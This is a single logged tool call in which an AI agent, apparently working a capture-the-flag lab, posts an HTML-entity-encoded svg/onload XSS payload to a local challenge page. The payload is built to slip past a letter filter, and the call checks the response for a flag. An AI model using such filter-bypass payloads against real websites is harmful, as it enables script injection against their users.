# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证HTML实体编码payload是否绕过a/b/c过滤并在响应中保留编码形式","directly_call_identifier":"unicode_escape_xss_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"Sorry","method":"POST","post-params":"name=\u003csvg/onload=\u0026#116;\u0026#104;\u0026#114;\u0026#111;\u0026#119;('XSS')\u003e","redirect-times":3,"regexp-match":"(?i)(flag|\u0026#116;|throw)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"next_movements":[{"id":"unicode_escape_bypass","op":"doing"}]}
```

